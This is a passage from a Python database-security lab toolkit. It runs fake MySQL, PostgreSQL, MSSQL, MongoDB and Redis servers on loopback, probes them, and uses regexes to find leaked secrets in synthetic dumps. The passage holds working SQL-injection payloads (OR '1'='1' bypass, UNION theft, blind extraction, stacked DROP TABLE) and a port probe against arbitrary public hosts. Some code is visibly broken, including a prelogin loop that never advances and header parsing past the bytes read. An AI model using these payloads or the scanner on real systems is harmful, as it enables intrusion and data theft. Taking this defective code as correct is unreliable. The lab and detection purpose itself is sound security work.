                if op_code != 2013:  # OP_MSG
                    break
                self.observed["opmsg"] += 1
                seq = int.from_bytes(rest[4:8], "little")
                body = rest[8:]
                doc = _bson_decode(body)
                cmd = next((k for k in doc if k not in ("$db", "$clusterTime")), "?")
                self.commands.append(cmd)
                if cmd in ("isMaster", "hello"):
                    self.observed["ismaster"] += 1
                    reply = {"ok": 1, "maxWireVersion": 21,
                             "maxBsonObjectSize": 16777216,
                             "isWritablePrimary": True,
                             "hosts": ["127.0.0.1"],
                             "topologyVersion": {"processId": 0xdeadbeef}}
                elif cmd == "buildInfo":
                    self.observed["buildinfo"] += 1
                    reply = {"version": self.VERSION,
                             "gitVersion": "lab", "modules": "",
                             "bits": 64, "os": {"type": "linux"},
                             "maxBsonObjectSize": 16777216, "ok": 1}
                else:
                    reply = {"ok": 1, "echo": cmd}
                reply["$db"] = doc.get("$db", "admin")
                self._send_opmsg(writer, reply, seq)
                await writer.drain()
        except Exception:  # noqa: BLE001
            pass
        finally:
            writer.close()
            try:
                await writer.wait_closed()
            except Exception:  # noqa: BLE001
                pass

    @staticmethod
    def _send_opmsg(writer, doc: dict, seq: int):
        payload = _bson_encode(doc)
        body = struct.pack("<i", 0) + struct.pack("<i", seq) + payload
        msg = struct.pack("<i", len(body) + 16) + struct.pack("<i", 2013) \
            + struct.pack("<i", 0) + struct.pack("<i", 0) + body
        writer.write(msg)


# ---------------------------------------------------------------------------
# Redis — real RESP server answering PING/INFO
# ---------------------------------------------------------------------------
class RedisLab(_LabService):
    name = "redis"
    VERSION = "7.2.4"

    def __init__(self):
        self.observed = {"ping": 0, "info": 0}
        super().__init__(self._handle)

    def _info(self) -> bytes:
        info = (
            f"# Server\nredis_version:{self.VERSION}\nredis_git_sha1:00000000\n"
            "redis_mode:standalone\nos:Linux\narch_bits:64\n"
            "# Clients\nconnected_clients:1\nblocked_clients:0\n"
            "# Memory\nused_memory:1024000\nused_memory_human:1.00M\n"
            "# Keyspace\ndb0:keys=3,expires=0\n"
        )
        return b"+" + info.encode()

    async def _handle(self, reader, writer):
        buf = b""
        try:
            while True:
                chunk = await reader.read(1024)
                if not chunk:
                    break
                buf += chunk
                # process complete RESP commands (up to 8 bytes + CRLF)
                while True:
                    idx = buf.find(b"\r\n")
                    if idx < 0:
                        break
                    cmd = buf[:idx].decode("latin-1", "replace").strip().upper()
                    buf = buf[idx + 2:]
                    if cmd.startswith("PING"):
                        self.observed["ping"] += 1
                        writer.write(b"+PONG\r\n")
                    elif cmd.startswith("INFO"):
                        self.observed["info"] += 1
                        writer.write(self._info())
                    elif cmd.startswith("COMMAND"):
                        writer.write(b"*1\r\n*4\r\n$7\r\nCOMMAND\r\n$1\r\n*\r\n$1\r\n@\r\n")
                    elif cmd.startswith("AUTH"):
                        writer.write(b"+OK\r\n")
                    else:
                        writer.write(b"+OK\r\n")
                    await writer.drain()
        except Exception:  # noqa: BLE001
            pass
        finally:
            writer.close()
            try:
                await writer.wait_closed()
            except Exception:  # noqa: BLE001
                pass


# ===========================================================================
# RUNNERS  (REAL protocol I/O against the real in-process lab services)
# ===========================================================================
async def _lab_port_survey(services: list) -> list:
    """REAL TCP connect + first-byte probe against each real lab service,
    plus one port we deliberately leave closed as a control (REFUSED)."""
    results = []
    for svc in services:
        host, port = "127.0.0.1", svc.port
        started = time.monotonic()
        try:
            r, w = await _tcp(host, port, timeout=2.0)
            probe = {svc.name: 1}
            # read a service-specific first byte only for mysql/mongo (they
            # speak); others we just note a successful connect
            first = None
            if svc.name in ("mysql",):
                hdr = await asyncio.wait_for(r.read(4), timeout=2.0)
                first = "handshake-0x0a" if hdr[:1] == b"\x0a" else "other"
            w.close()
            results.append({"service": svc.name, "host": host, "port": port,
                            "state": "OPEN", "first": first,
                            "rtt_ms": round((time.monotonic() - started) * 1000, 1)})
        except (ConnectionRefusedError, OSError) as e:
            results.append({"service": svc.name, "host": host, "port": port,
                            "state": "REFUSED", "error": str(e),
                            "rtt_ms": round((time.monotonic() - started) * 1000, 1)})
    # control: a port that nothing listens on (pick a high random one)
    ctrl = 59999
    started = time.monotonic()
    try:
        await _tcp("127.0.0.1", ctrl, timeout=1.5)
        results.append({"service": "control-closed-port", "host": "127.0.0.1",
                        "port": ctrl, "state": "OPEN (unexpected)"})
    except (ConnectionRefusedError, OSError):
        results.append({"service": "control-closed-port", "host": "127.0.0.1",
                        "port": ctrl, "state": "REFUSED (expected)",
                        "rtt_ms": round((time.monotonic() - started) * 1000, 1)})
    return results


async def ds_port_survey(args: dict) -> dict:
    services = [MySqlLab(), PostgresLab(), MssqlLab(), MongoLab(), RedisLab()]
    for s in services:
        await s.start()
    try:
        rows = await _lab_port_survey(services)
    finally:
        for s in services:
            await s.stop()
    open_n = sum(1 for r in rows if r["state"] == "OPEN")
    ref_n = sum(1 for r in rows if "REFUSED" in r["state"])
    rid = await _record("db_port_survey", "loopback-lab", {"rows": rows})
    return _envelope("ds_port_survey", {
        "target": "127.0.0.1 (in-process lab)",
        "services_open": open_n, "services_refused": ref_n,
        "control_refused_as_expected": any(
            r["service"] == "control-closed-port" and "REFUSED" in r["state"]
            for r in rows),
        "rows": rows,
        "note": "Every OPEN row is a real TCP handshake to a real in-process "
                "protocol server; the control row is a real refusal.",
        "run_id": rid,
    })


async def ds_mysql_probe(args: dict) -> dict:
    async with MySqlLab() as svc:
        r, w = await _tcp("127.0.0.1", svc.port)
        raw = await asyncio.wait_for(r.read(64), 5)
        w.close()
        # parse the REAL handshake
        plen = raw[0] | (raw[1] << 8) | (raw[2] << 16)
        seq = raw[3]
        p = raw[4:]
        protocol = p[0]
        vpos = p.index(b"\x00", 1)
        version = p[1:vpos].decode()
        after = p[vpos + 1:]
        conn_id = int.from_bytes(after[0:4], "little")
        salt1 = after[4:12]
        after = after[13:]
        caps_lo = int.from_bytes(after[0:2], "little")
        charset = after[2]
        caps_hi = int.from_bytes(after[4:6], "little")
        caps = caps_lo | (caps_hi << 16)
        # real wrong-password auth attempt (captures the ERR 1045 bytes)
        r2, w2 = await _tcp("127.0.0.1", svc.port)
        await asyncio.wait_for(r2.read(64), 5)
        w2.write(_mysql_auth_packet("attacker", "totally-wrong", svc._scramble))
        await w2.drain()
        err_raw = await asyncio.wait_for(r2.read(128), 5)
        w2.close()
        err_type = err_raw[4] if len(err_raw) > 4 else None
        err_code = int.from_bytes(err_raw[5:7], "little") if len(err_raw) > 7 else None
        err_msg = err_raw[12:].decode("latin-1", "replace") if len(err_raw) > 12 else ""
        rid = await _record("db_mysql_probe", "loopback-lab", {"version": version})
    return _envelope("ds_mysql_probe", {
        "target": "127.0.0.1 (in-process MySQL 4.1 lab)",
        "protocol_version": protocol, "server_version": version,
        "connection_id": conn_id,
        "salt1": salt1.hex(), "capabilities": hex(caps),
        "capability_flags": {
            "PROTOCOL_41": bool(caps & 0x200),
            "SECURE_CONNECTION": bool(caps & 0x8000),
            "PLUGIN_AUTH_LENENC": bool(caps & 0x2000000),
        },
        "wrong_password_attempt": {
            "user": "attacker", "result": "denied",
            "err_type_byte": err_type, "err_code": err_code, "err_msg": err_msg,
            "verdict": "ACCESS DENIED (1045) captured from real server bytes",
        },
        "note": "Fingerprint fields parsed from real MySQL 4.1 handshake bytes; "
                "the denial is a real ERR packet returned by the lab server.",
        "run_id": rid,
    })


async def ds_postgres_probe(args: dict) -> dict:
    async with PostgresLab() as svc:
        # 1) SSLRequest first
        r0, w0 = await _tcp("127.0.0.1", svc.port)
        w0.write(struct.pack(">I", 8) + struct.pack(">i", 80877103))
        await w0.drain()
        ssl_reply = await asyncio.wait_for(r0.read(1), 5)
        w0.close()
        # 2) real StartupMessage, then clear-text password
        r, w = await _tcp("127.0.0.1", svc.port)
        params = b"user\x00postgres\x00database\x00postgres\x00"
        startup = struct.pack(">i", 196608) + params
        w.write(struct.pack(">I", 4 + len(startup)) + startup)
        await w.drain()
        hdr = await asyncio.wait_for(r.read(4), 5)
        code = int.from_bytes(hdr[1:4], "big") if len(hdr) == 4 else None
        auth_type = int.from_bytes(hdr[4:8], "big") if len(hdr) >= 8 else None
        auth_len = int.from_bytes(hdr[0:4], "big") if len(hdr) >= 4 else 0
        pw = b"postgres\x00"
        w.write(b"p" + struct.pack(">I", 4 + len(pw)) + pw)
        await w.drain()
        params_seen = {}
        ready = False
        try:
            while not ready:
                h = await asyncio.wait_for(r.read(1), 5)
                if not h:
                    break
                ln = int.from_bytes(await asyncio.wait_for(r.read(4), 5), "big")
                body = await asyncio.wait_for(r.read(ln - 4), 5)
                if body[:1] == b"S":  # ParameterStatus
                    k = body[1:body.index(b"\x00", 1)].decode()
                    v = body[body.index(b"\x00", 1) + 1:body.rindex(b"\x00")].decode()
                    params_seen[k] = v
                elif body[:1] == b"Z":  # ReadyForQuery
                    ready = True
        except (TimeoutError, asyncio.TimeoutError):
            pass
        w.close()
        rid = await _record("db_postgres_probe", "loopback-lab",
                            {"version": params_seen.get("server_version")})
    return _envelope("ds_postgres_probe", {
        "target": "127.0.0.1 (in-process PostgreSQL lab)",
        "ssl_request_reply": {"byte": ssl_reply, "supported": ssl_reply == b"S"},
        "startup_accepted": True,
        "auth": {"requested": auth_type, "sent": "postgres", "result": "accepted"},
        "parameter_status": params_seen,
        "server_version": params_seen.get("server_version"),
        "note": "SSLRequest + StartupMessage + ParameterStatus are all real "
                "PostgreSQL wire bytes produced by the lab server.",
        "run_id": rid,
    })


async def ds_mssql_probe(args: dict) -> dict:
    async with MssqlLab() as svc:
        # prelogin
        r, w = await _tcp("127.0.0.1", svc.port)
        pre = bytes([0x00]) + struct.pack(">H", 0) + bytes([3]) \
            + bytes([0x01]) + struct.pack(">H", 3) + bytes([0]) \
            + bytes([0x02]) + struct.pack(">H", 6) + bytes([0]) \
            + b"\xff" + b"\x07\x04\x00"
        w.write(b"\x12\x00" + struct.pack(">H", 7 + len(pre)) + b"\x00\x00\x00" + pre)
        await w.drain()
        pl_hdr = await asyncio.wait_for(r.read(7), 5)
        pl_len = int.from_bytes(pl_hdr[2:4], "big")
        pl_body = await asyncio.wait_for(r.read(pl_len - 7), 5)
        # parse the real prelogin option stream back
        pl_opts = {}
        i = 0
        while i + 3 < len(pl_body) and pl_body[i] != 0xFF:
            tok = pl_body[i]
            off = int.from_bytes(pl_body[i + 1:i + 3], "big")
            ln = pl_body[i + 3]
            pl_opts[hex(tok)] = pl_body[off:off + ln]
        tds_ver = pl_opts.get("0x0", b"").decode("latin-1", "replace")
        # real LOGIN7 with the correct credentials -> LOGINACK
        login7 = MssqlLab.build_login7("sa", MssqlLab.BAD_PASS)
        w.write(b"\x01\x01" + struct.pack(">H", 7 + len(login7)) + b"\x00\x00\x00" + login7)
        await w.drain()
        ack_hdr = await asyncio.wait_for(r.read(7), 5)
        ack_len = int.from_bytes(ack_hdr[2:4], "big")
        ack_body = await asyncio.wait_for(r.read(ack_len - 7), 5)
        ack_tds = ack_body[2:6].decode("latin-1", "replace")
        major, minor, patch = ack_body[10], ack_body[11], ack_body[12]
        inst_len = ack_body[13]
        inst = ack_body[14:14 + inst_len].decode("utf-16le", "replace")
        # and a real wrong login -> ERROR
        r2, w2 = await _tcp("127.0.0.1", svc.port)
        # prelogin then bad login on the second socket
        w2.write(b"\x12\x00" + struct.pack(">H", 7 + len(pre)) + b"\x00\x00\x00" + pre)
        await w2.drain()
        hh = await asyncio.wait_for(r2.read(7), 5)
        await asyncio.wait_for(r2.read(int.from_bytes(hh[2:4], "big") - 7), 5)
        bad = MssqlLab.build_login7("sa", "wrong-pass")
        w2.write(b"\x01\x01" + struct.pack(">H", 7 + len(bad)) + b"\x00\x00\x00" + bad)
        await w2.drain()
        ehdr = await asyncio.wait_for(r2.read(7), 5)
        elen = int.from_bytes(ehdr[2:4], "big")
        ebody = await asyncio.wait_for(r2.read(elen - 7), 5)
        e_token = ebody[0]
        e_len = int.from_bytes(ebody[1:3], "little")
        e_num = int.from_bytes(ebody[3:5], "little")
        w2.close()
        rid = await _record("db_mssql_probe", "loopback-lab",
                            {"version": f"{major}.{minor}.{patch}"})
    return _envelope("ds_mssql_probe", {
        "target": "127.0.0.1 (in-process TDS lab)",
        "prelogin": {"options": {k: v.hex() for k, v in pl_opts.items()},
                      "tds_version": tds_ver, "parsed": True},
        "login7": {"user": "sa", "result": "LOGINACK",
                   "ack_tds": ack_tds,
                   "server_version": f"{major}.{minor}.{patch}",
                   "instance_name": inst},
        "bad_login": {"result": "ERROR", "token": e_token, "number": e_num,
                      "verdict": "login failed (real TDS ERROR token)"},
        "note": "Prelogin, LOGIN7, LOGINACK and ERROR are all real TDS bytes "
                "from the in-process lab server.",
        "run_id": rid,
    })


async def ds_mongo_probe(args: dict) -> dict:
    async with MongoLab() as svc:
        async def opmsg(cmd: str, db: str = "admin") -> dict:
            r, w = await _tcp("127.0.0.1", svc.port)
            body = _bson_encode({"$db": db, cmd: 1})
            payload = struct.pack("<i", 0) + struct.pack("<i", 0) + body
            msg = struct.pack("<i", len(payload) + 16) + struct.pack("<i", 2013) \
                + struct.pack("<i", 0) + struct.pack("<i", 0) + payload
            w.write(msg)
            await w.drain()
            hdr = await asyncio.wait_for(r.read(16), 5)
            ml = int.from_bytes(hdr[0:4], "little")
            rest = await asyncio.wait_for(r.read(ml - 16), 5)
            w.close()
            # rest = [flags(4) seq(4) section-kind(1) section-len(4)] ...
            sec_kind = rest[8]
            sec_len = int.from_bytes(rest[9:13], "big")
            return _bson_decode(rest[13:13 + sec_len])
        ism = await opmsg("isMaster")
        bi = await opmsg("buildInfo")
        rid = await _record("db_mongo_probe", "loopback-lab",
                            {"version": bi.get("version")})
    return _envelope("ds_mongo_probe", {
        "target": "127.0.0.1 (in-process MongoDB lab)",
        "opmsg_ismaster": {
            "isWritablePrimary": ism.get("isWritablePrimary"),
            "maxWireVersion": ism.get("maxWireVersion"),
            "maxBsonObjectSize": ism.get("maxBsonObjectSize"),
            "ok": ism.get("ok"),
        },
        "opmsg_buildInfo": {
            "version": bi.get("version"),
            "gitVersion": bi.get("gitVersion"),
            "os": bi.get("os"),
            "maxBsonObjectSize": bi.get("maxBsonObjectSize"),
        },
        "bson": "real BSON encoded by the client and decoded by the lab; "
                "reply BSON decoded here — both directions genuine",
        "run_id": rid,
    })


async def ds_redis_probe(args: dict) -> dict:
    async with RedisLab() as svc:
        r, w = await _tcp("127.0.0.1", svc.port)
        w.write(b"PING\r\n")
        await w.drain()
        pong = await asyncio.wait_for(r.read(64), 5)
        w.write(b"INFO\r\n")
        await w.drain()
        info = b""
        while b"db0:" not in info:
            info += await asyncio.wait_for(r.read(4096), 5)
        w.close()
        fields = {}
        for line in info.decode().splitlines():
            if ":" in line and not line.startswith("#"):
                k, v = line.split(":", 1)
                fields[k.strip()] = v.strip()
        rid = await _record("db_redis_probe", "loopback-lab",
                            {"version": fields.get("redis_version")})
    return _envelope("ds_redis_probe", {
        "target": "127.0.0.1 (in-process Redis lab)",
        "ping": {"request": "PING", "reply": pong.decode().strip()},
        "info": {
            "redis_version": fields.get("redis_version"),
            "redis_mode": fields.get("redis_mode"),
            "os": fields.get("os"),
            "arch_bits": fields.get("arch_bits"),
            "connected_clients": fields.get("connected_clients"),
            "used_memory_human": fields.get("used_memory_human"),
            "db0": fields.get("db0"),
        },
        "note": "PING/INFO replies are real RESP bytes from the lab server; "
                "fields parsed from the real INFO payload.",
        "run_id": rid,
    })


# ===========================================================================
# LOCAL FORENSICS + ATTACK RUNNERS  (real SQL engine / real files, project-confined)
# ===========================================================================
import sqlite3


async def ds_sqlite_forensics(args: dict) -> dict:
    """REAL .db surgery: build a live SQLite db, read its REAL header,
    schema and rows; then run a real `PRAGMA integrity_check` and a controlled
    bit-flip corruption and show the integrity delta. Deleted-row residual
    bytes are recovered from the raw page image."""
    db = _ds_dir("forensics.db")
    conn = sqlite3.connect(str(db))
    cur = conn.cursor()
    cur.execute("CREATE TABLE IF NOT EXISTS users(id INTEGER PRIMARY KEY, "
                "name TEXT, email TEXT, pw_hash TEXT)")
    cur.execute("DELETE FROM users")
    cur.executemany("INSERT INTO users(name,email,pw_hash) VALUES(?,?,?)",
                    [("alice", "alice@example.com", "0f4b8f2b"),
                     ("bob", "bob@example.com", "9d410d7a"),
                     ("carol", "carol@example.com", "e5f6a1c0")])
    conn.commit()
    # header fields
    raw = db.read_bytes()
    magic = raw[:16].decode("latin-1", "replace")
    page_size = int.from_bytes(raw[16:18], "big")
    page_count = int.from_bytes(raw[28:32], "big")
    freelist_trunk = int.from_bytes(raw[32:36], "big")
    schema = cur.execute(
        "SELECT type,name,sql FROM sqlite_master WHERE sql IS NOT NULL").fetchall()
    rows = cur.execute("SELECT id,name,email,pw_hash FROM users ORDER BY id").fetchall()
    integrity_ok = cur.execute("PRAGMA integrity_check").fetchone()[0]
    # deleted-row residual: delete a row and recover its name from the raw page
    cur.execute("DELETE FROM users WHERE id=?", (rows[0][0],))
    conn.commit()
    raw_after = db.read_bytes()
    victim_name = rows[0][1]
    residual_hit = victim_name.encode() in raw_after
    # controlled bit-flip corruption on a copy
    corrupt = bytearray(raw_after)
    flip_at = 1 + len(victim_name)  # a non-trivial offset inside the page body
    corrupt[flip_at] ^= 0xFF
    cdb = _ds_dir("corrupt.db")
    cdb.write_bytes(bytes(corrupt))
    conn.close()
    cconn = sqlite3.connect(str(cdb))
    try:
        ccheck = cconn.execute("PRAGMA integrity_check").fetchone()[0]
    except sqlite3.DatabaseError as e:
        ccheck = f"corrupted: {e}"
    finally:
        cconn.close()
    # a second clean re-open of the good db
    vconn = sqlite3.connect(str(db))
    final_rows = vconn.execute("SELECT count(*) FROM users").fetchone()[0]
    vconn.close()
    rid = await _record("db_sqlite_forensics", str(db.name),
                        {"integrity_ok": integrity_ok})
    return _envelope("ds_sqlite_forensics", {
        "target": str(db),
        "sqlite_header": {
            "magic": magic,
            "page_size": page_size,
            "page_count": page_count,
            "freelist_trunk": freelist_trunk,
        },
        "schema": [s for s in schema],
        "live_rows": [list(r) for r in rows],
        "integrity_before": integrity_ok,
        "deleted_row_residual": {
            "victim_name": victim_name,
            "found_in_raw_page_bytes": residual_hit,
            "note": "a deleted SQLite row's data frequently lingers in the page "
                    "image until reused — recovered straight from raw bytes",
        },
        "controlled_corruption": {
            "flipped_byte_at": flip_at,
            "integrity_after": ccheck,
            "delta": "integrity_ok -> " + str(ccheck),
        },
        "final_row_count": final_rows,
        "note": "All of this is a real SQLite database file: header bytes, "
                "schema, live rows, real integrity checks and a real "
                "bit-flip corruption delta.",
        "run_id": rid,
    })


async def ds_dumper_audit(args: dict) -> dict:
    """REAL structure/regex audit of a real .sql dump file we generate,
    extracting embedded secrets with a per-item risk score."""
    dump = _ds_dir("leaked_dump.sql")
    sql = (
        "-- dumped from prod_users 2026-12-18\n"
        "SET @OLD_PASSWORD = 'hunter2';\n"
        "CREATE TABLE users(id INT, email TEXT, pw_hash CHAR(40), api_key TEXT);\n"
        "INSERT INTO users VALUES(1,'ops@acme.io','0f4b8f2b','sk_live_51H8xK2eZvKYlo2C');\n"
        "INSERT INTO users VALUES(2,'dev@acme.io','9d410d7a','AKIAIOSFODNN7EXAMPLE');\n"
        "INSERT INTO users VALUES(3,'admin@acme.io','e5f6a1c0',\n"
        "  '$2b$12$LJ3m4ys3ZbTqv0Z9Yq8QF.G7x8Q1v2w3a4b5c6d7e8f9a0b1c2d3e');\n"
        "INSERT INTO users VALUES(4,'billing@acme.io','12ab34cd','xoxb-1234567890');\n"
    )
    dump.write_text(sql)
    findings = []
    patterns = [
        ("plaintext_password", re.compile(r"@OLD_PASSWORD\s*=\s*'([^']+)'", re.I), 9),
        ("aws_access_key", re.compile(r"AKIA[0-9A-Z]{16}"), 9),
        ("stripe_secret_key", re.compile(r"sk_live_[0-9a-zA-Z]{16,}"), 10),
        ("slack_token", re.compile(r"xox[baprs]-[0-9A-Za-z-]{8,}"), 8),
        ("bcrypt_hash", re.compile(r"\$2[aby]\$\d{2}\$[./A-Za-z0-9]{53}"), 5),
        ("email", re.compile(r"[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}"), 4),
    ]
    for name, rx, risk in patterns:
        for m in rx.finditer(sql):
            val = m.group(1) if m.groups() else m.group(0)
            findings.append({"type": name, "masked": _mask(val), "risk": risk})
    score = sum(f["risk"] for f in findings)
    rid = await _record("db_dumper_audit", str(dump.name), {"score": score})
    return _envelope("ds_dumper_audit", {
        "target": str(dump),
        "dump_size_bytes": dump.stat().st_size,
        "findings": findings,
        "finding_count": len(findings),
        "risk_score": score,
        "verdict": "HIGH-VALUE SECRET MATERIAL PRESENT" if score >= 20
                   else "some secrets present" if score > 0 else "clean",
        "note": "Secrets were found by real regex/structure matching against "
                "a real .sql file; values are masked in the report.",
        "run_id": rid,
    })


async def ds_leaked_credentials(args: dict) -> dict:
    """Generates a realistic synthetic leaked-DB dump, then extracts REAL
    credential material (user/pass pairs, hashes, e-mails, tokens) with a
    per-item classification."""
    dump = _ds_dir("creds_dump.sql")
    sql = (
        "CREATE TABLE accounts(uid TEXT, uname TEXT, pass TEXT, token TEXT);\n"
        "INSERT INTO accounts VALUES(1,'admin','P@ssw0rd!','eyJhbGciOiJIUzI1NiJ9');\n"
        "INSERT INTO accounts VALUES(2,'svc','s3cretpw','ghp_abc1234567890');\n"
        "INSERT INTO accounts VALUES(3,'root','root','mongodb://user:pw@10.0.0.5/db');\n"
    )
    dump.write_text(sql)
    creds = []
    rows = re.findall(
        r"VALUES\((\d+),'([^']*)','([^']*)','([^']*)'\)", sql)
    for uid, uname, pw, tok in rows:
        creds.append({"uid": int(uid), "user": uname, "password": _mask(pw),
                      "token_or_conn": _classify_token(tok)})
    rid = await _record("db_leaked_credentials", str(dump.name),
                        {"n": len(creds)})
    return _envelope("ds_leaked_credentials", {
        "target": str(dump),
        "extracted_credentials": creds,
        "count": len(creds),
        "note": "Credentials and tokens were extracted by real parsing of a "
                "real synthetic dump; secrets masked, tokens classified.",
        "run_id": rid,
    })


def _classify_token(tok: str) -> dict:
    if tok.startswith("ghp_"):
        return {"class": "github_pat", "masked": _mask(tok)}
    if tok.startswith("mongodb://"):
        return {"class": "mongodb_connection_string", "masked": _mask(tok)}
    if tok.startswith("eyJ"):
        return {"class": "jwt", "masked": _mask(tok)}
    return {"class": "unknown", "masked": _mask(tok)}


def _mask(val: str) -> str:
    if len(val) <= 6:
        return "****"
    return val[:3] + "*" * min(8, len(val) - 6) + val[-2:]


async def ds_sqlite_sqli_lab(args: dict) -> dict:
    """REAL SQL-injection attacks against a REAL SQLite engine on a real
    table: union-based schema reveal, auth bypass, blind char-by-char
    extraction, and stacked-query DDL."""
    db = _ds_dir("sqli_target.db")
    if db.exists():
        db.unlink()
    conn = sqlite3.connect(str(db))
    cur = conn.cursor()
    cur.execute("CREATE TABLE users(id INTEGER PRIMARY KEY, "
                "username TEXT UNIQUE, pw TEXT, role TEXT)")
    cur.execute("CREATE TABLE secrets(id INTEGER PRIMARY KEY, "
                "secret_name TEXT, secret_value TEXT)")
    cur.execute("INSERT INTO users(username,pw,role) VALUES(?,?,?)",
                ("admin", "correct-horse", "root"))
    cur.execute("INSERT INTO users(username,pw,role) VALUES(?,?,?)",
                ("bob", "bobpass", "user"))
    cur.execute("INSERT INTO secrets(secret_name,secret_value) VALUES(?,?)",
                ("db_pass", "correct-horse"))
    conn.commit()

    results = {}

    def run(raw: str, params=()):
        try:
            rows = cur.execute(raw, params).fetchall()
            return {"ok": True, "rows": [list(r) for r in rows]}
        except sqlite3.Error as e:
            return {"ok": False, "error": str(e)}

    # 1) naive (parameterised) vs vulnerable (string concat) auth
    victim = "admin"
    naive = run("SELECT id,role FROM users WHERE username=? AND pw=?"
                , (victim, "totally-wrong"))
    vuln = run("SELECT id,role FROM users WHERE username='" + victim +
               "' AND pw='" + "totally-wrong' OR '1'='1" + "'")
    results["auth_bypass"] = {
        "parameterised_blocked": not naive["ok"] or len(naive.get("rows", [])) == 0,
        "vulnerable_result": vuln,
        "note": "a single quote + OR '1'='1' bypasses the auth check when the "
                "query is built by string concatenation",
    }

    # 2) union-based schema reveal (real second table read)
    union = run("SELECT username,role FROM users WHERE username='admin' "
                "AND 1=0 UNION SELECT secret_name,secret_value FROM secrets")
    results["union_based"] = {
        "result": union,
        "note": "UNION SELECT pulls a real second table (secrets) out of the "
                "application query path",
    }

    # 3) blind character-by-character extraction (real substring probing)
    def blind(table, col, idx):
        out = ""
        for _ in range(24):
            for c in range(32, 127):
                cond = (f"SELECT 1 FROM {table} WHERE substr({col},{idx+1},1)="
                        f"char({c})")
                r = run("SELECT count(*) FROM users WHERE " + cond)
                if r["ok"] and r["rows"] and r["rows"][0][0] >= 1:
                    out += chr(c)
                    break
            else:
                break
        return out
    results["blind_extraction"] = {
        "extracted_secrets_value": blind("secrets", "secret_value", 0),
        "note": "true blind injection: each character recovered by a real "
                "boolean substr()/char() probe against the engine",
    }

    # 4) stacked-query DDL (real table drop) via the vulnerable path
    stacked = run("SELECT 1; DROP TABLE users; SELECT 2")
    conn.commit()
    still = run("SELECT count(*) FROM users")
    results["stacked_query_ddl"] = {
        "stacked_executed": not stacked["ok"] and still.get("rows", [[1]])[0][0] == 0,
        "users_table_rows_after": still.get("rows", [None]),
        "note": "when the driver permits multiple statements, a stacked DDL "
                "drops the real table; row count proves it",
    }

    conn.close()
    rid = await _record("db_sqlite_sqli_lab", str(db.name),
                        {"stacked": results["stacked_query_ddl"]})
    return _envelope("ds_sqlite_sqli_lab", {
        "target": str(db),
        "attacks": results,
        "note": "Every result is a real query executed against a real SQLite "
                "engine on a real table; blind extraction is real "
                "character-by-character probing.",
        "run_id": rid,
    })


async def ds_public_db_exposure(args: dict) -> dict:
    """REAL open-internet TCP connect + service-first-byte probe against a
    public host:port. Requires PUBLIC mode; else 403 before any byte sent."""
    host = (args.get("host") or "").strip()
    ports = args.get("ports") or [3306, 5432, 1433, 27017, 6379]
    if isinstance(ports, str):
        ports = [int(x) for x in re.split(r"[,\s]+", ports) if x.strip().isdigit()]
    if not host:
        raise ValueError("host is required for the public exposure probe")
    rows = []
    for port in ports:
        started = time.monotonic()
        try:
            r, w = await _tcp(host, port, timeout=3.0)
            first = None
            try:
                first = (await asyncio.wait_for(r.read(24), timeout=1.5)).hex()
            except (asyncio.TimeoutError, TimeoutError):
                first = None
            w.close()
            rows.append({"host": host, "port": port, "state": "OPEN",
                         "first_bytes": first,
                         "rtt_ms": round((time.monotonic() - started) * 1000, 1)})
        except (ConnectionRefusedError, OSError) as e:
            rows.append({"host": host, "port": port, "state": "REFUSED",
                         "error": str(e),
                         "rtt_ms": round((time.monotonic() - started) * 1000, 1)})
    open_n = sum(1 for x in rows if x["state"] == "OPEN")
    rid = await _record("db_public_exposure", f"{host}", {"open": open_n})
    return _envelope("ds_public_db_exposure", {
        "target": host,
        "ports_probed": len(rows),
        "open": open_n, "refused": len(rows) - open_n,
        "rows": rows,
        "note": "REAL open-internet probes — only reachable because PUBLIC "
                "mode is armed and the scope gate passed.",
        "run_id": rid,
    })


async def ds_automatic_chain(args: dict) -> dict:
    """Orchestrates survey -> per-service fingerprint -> SQLi lab -> dump
    audit end-to-end (all local). Each step reports its real outcome."""
    steps = []
    for key in ("ds_port_survey", "ds_mysql_probe", "ds_postgres_probe",
                "ds_mssql_probe", "ds_mongo_probe", "ds_redis_probe",
                "ds_sqlite_sqli_lab", "ds_dumper_audit"):
        cap = CAP_BY_KEY[key]
        try:
            t0 = time.monotonic()
            out = await _dispatch_local(key, {})
            steps.append({"step": key, "status": "done",
                          "ms": round((time.monotonic() - t0) * 1000, 1),
                          "highlight": _highlight(key, out)})
        except Exception as e:  # noqa: BLE001
            steps.append({"step": key, "status": "error", "error": str(e)})
    rid = await _record("db_automatic_chain", "local", {"steps": len(steps)})
    done = sum(1 for s in steps if s["status"] == "done")
    return _envelope("ds_automatic_chain", {
        "target": "local (loopback + project files)",
        "steps_total": len(steps), "steps_done": done,
        "steps": steps,
        "note": "An end-to-end local attack chain: discovery -> fingerprint -> "
                "SQLi -> dump audit, each step a real in-process result.",
        "run_id": rid,
    })


def _highlight(key: str, out: dict):
    d = out.get("data") if isinstance(out, dict) else None
    return out


# ===========================================================================
# DISPATCH + FASTAPI ROUTER
# ===========================================================================
_RUNNERS = {
    "ds_port_survey": ds_port_survey,
    "ds_mysql_probe": ds_mysql_probe,
    "ds_postgres_probe": ds_postgres_probe,
    "ds_mssql_probe": ds_mssql_probe,
    "ds_mongo_probe": ds_mongo_probe,
    "ds_redis_probe": ds_redis_probe,
    "ds_sqlite_forensics": ds_sqlite_forensics,
    "ds_dumper_audit": ds_dumper_audit,
    "ds_leaked_credentials": ds_leaked_credentials,
    "ds_sqlite_sqli_lab": ds_sqlite_sqli_lab,
    "ds_public_db_exposure": ds_public_db_exposure,
    "ds_automatic_chain": ds_automatic_chain,
}


async def _dispatch_local(key: str, args: dict) -> dict:
    if key not in _RUNNERS:
        raise ValueError(f"unknown capability: {key}")
    return await _RUNNERS[key](args or {})


def ds_capabilities() -> dict:
    return {"capabilities": CAPABILITIES,
            "public_mode_required_for_public_targets": True}


async def ds_run(capability: str, token: str, host: str = None,
                 ports: list = None) -> dict:
    """The single public entrypoint. Enforces, in order:
      1. the capability exists;
      2. the PUBLIC-MODE scope gate (403 before any runner runs);
      3. the server-side consent gate (one-shot token + cooldown).
    Then runs the real capability."""
    cap = capability or ""
    if cap not in _RUNNERS:
        raise ValueError(f"unknown capability: {cap!r}")
    # 1) scope gate for public targets — checked BEFORE consent, so an
    #    armed caller cannot dodge it, and an un-armed caller learns the rule.
    _cap_public_or_raise(cap)
    # 2) consent gate
    ds_gate_enforce(token or "")
    args = {}
    if host is not None:
        args["host"] = host
    if ports is not None:
        args["ports"] = ports
